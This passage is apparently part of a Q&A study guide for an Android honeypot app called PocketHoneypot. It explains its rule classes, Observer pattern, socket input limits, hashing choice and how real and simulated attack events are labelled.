### Q18: How would you extend this project with a new rule?
> *"Create a new Java class that `extends DetectionRule`, implement the constructor calling `super("RuleName")`, implement `matches()`, `getSeverity()`, and `getDescription()`, and add `new MyNewRule()` to the `rules` array in `AttackStore`. Polymorphism automatically handles the rest."*

### Q19: What is the difference between an Abstract Class and an Interface?
> *"An abstract class can contain concrete state (fields like `name`) and implemented methods alongside abstract methods. A class can extend only one abstract class (`single inheritance`). An interface defines a pure contract with no instance state, and a class can implement multiple interfaces (e.g., `implements View.OnClickListener, StatusCallback`)."*

### Q20: Why do you format timestamps with `SimpleDateFormat`?
> *"The raw timestamp is an epoch millisecond value (`System.currentTimeMillis()`) which is machine-friendly but unreadable to human analysts. `SimpleDateFormat("HH:mm:ss")` converts it into a familiar 24-hour time representation."*

### Q21: What is the Observer pattern and where is it used?
> *"The Observer pattern defines a one-to-many dependency where a subject notifies observers of state changes. `AttackStore` is the subject; `DashboardActivity` and `FeedActivity` are the observers implementing `OnNewAttackListener`. When a new attack arrives, `AttackStore` notifies all registered listeners automatically without tight coupling."*

### Q22: What happens if an attacker sends an infinite stream of characters?
> *"In `HoneypotServer`, we implemented defensive limits: `MAX_LINE_LENGTH = 200`, `MAX_COMMANDS = 3`, and a `10,000 ms` read timeout on the socket. If an attacker floods the connection, the buffer truncates the line, stops reading after 3 commands, and forcefully closes the socket."*

### Q23: Why do you use `RecyclerView` instead of `ListView` in `FeedActivity`?
> *"`RecyclerView` enforces the **ViewHolder pattern**, recycling view objects as they scroll off-screen rather than inflating new views repeatedly. This drastically reduces CPU overhead and memory churn, ensuring 60 FPS smooth scrolling even with hundreds of logged attacks."*

### Q24: What is SHA-256 and why not MD5 or SHA-1?
> *"SHA-256 is a 256-bit cryptographic secure hash algorithm that produces a unique 64-character hexadecimal digest. MD5 and SHA-1 have known collision vulnerabilities where two different inputs can produce the same hash. SHA-256 is computationally infeasible to reverse or collide, making it compliant with modern NIST cybersecurity standards."*

### Q25: How does the app distinguish REAL from SIMULATED attacks?
> *"Every `AttackEvent` contains a `source` field. Sockets in `HoneypotServer` mark events with `'REAL'`. The on-device demo buttons in `AttackSimulator` mark events with `'SIMULATED'`. This forensic provenance is stored permanently in the event and displayed in the Live Feed and Detail screen."*

---

*PocketHoneypot — Clean OOP Architecture, Event-Driven Concurrency & Cyber Threat Intelligence.* 🛡️
